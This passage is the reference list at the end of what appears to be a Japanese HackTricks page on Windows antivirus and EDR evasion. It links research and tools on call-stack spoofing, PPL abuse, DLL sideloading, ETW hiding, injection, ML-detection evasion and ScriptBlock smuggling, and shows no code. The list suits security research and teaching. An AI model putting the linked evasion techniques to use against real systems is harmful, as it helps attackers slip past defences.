- [5] [Elastic – コールスタック：マルウェアにもう見逃しはない](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – ドキュメント](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – サンプル](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – サンプル](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – コールスタックスプーフィングPIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – DarkCloud Stealerの新たな感染チェーンとConfuserExベースの難読化](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – ゼロトラストを信頼すべきか？Zscalerの端末状態チェックを回避する](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – ToolShell以前：Storm-2603の過去のランサムウェア活動を探る](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading：転送エクスポートの悪用](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Windows 11の転送エクスポート一覧（apis_fwd.txt）](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – ダイナミックリンクライブラリの検索順序](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – プロセスのセキュリティとアクセス権](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKUリファレンス（MS-PPSEC）](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – プロセス モニター](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPLランチャー](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – 保護プロセスライト（PPL）の支援によるEDRへの対抗](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – フォルダーリダイレクト手法でWindows Defenderの保護シェルを破る](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – mklinkコマンドのリファレンス](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – 純白のカーテンの向こう側：RATからビルダー、そしてコーダーへ](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealerが街にやってくる：新たな野心的情報窃取マルウェア](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – ChromeのApp-Bound暗号化を復号する](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader：APIトレースでNode.jsマルウェアを無力化](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [眠れる美女：Crystal PalaceでAdaptixを眠らせる](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – プロセスパラメーターのポイズニング](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange サイバーディフェンス – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [眠れる美女 II：CFG、CET、スタック偽装](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekkoのスリープ難読化](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Dotnet ETWを隠す](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - レッドチーム作戦におけるChromeリモートデスクトップの悪用：実践ガイド](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged：Defenderの修復ドライバーをカーネル操作プリミティブとして武器化する](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [MDSec Function Peekabooの関連コード](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo：LLVMを使った自己マスキング関数の作成](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - InjectSetConsoleのソースコード](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - CreatePipe関数](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - リダイレクトされた入力と出力を使用した子プロセスの作成](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy：WasmForgeでC#ツールを再構築](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - C# / .NETプロジェクトのコンパイル](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [DLLPartyの概念実証とソースコード](https://github.com/epersic/DLLParty)
- [47] [DLLParty — スレッドプール内部の悪用によるシェルコードレスDLLインジェクション](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024ベンチマークデータセットとthremberツール](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [EMBER2024を使用したレッドチームインプラントの評価](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – 機械学習ベースの検出を回避する](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – NetamLoaderのXAMLベース.NETローディングフレームワーク](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT列挙型](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scanメソッド](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - 2CLoaderの技術分析](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [tprtdll-Injectionの概要とエクスポート一覧](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Trusted-twinの自己インジェクションPoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Trusted-twinのプロセス間インジェクションPoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [ScriptBlock Smugglingに関する研究論文](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY PowerShell ScriptBlock の密輸 PoC](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [iPurple ScriptBlock Smuggling の解説記事](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
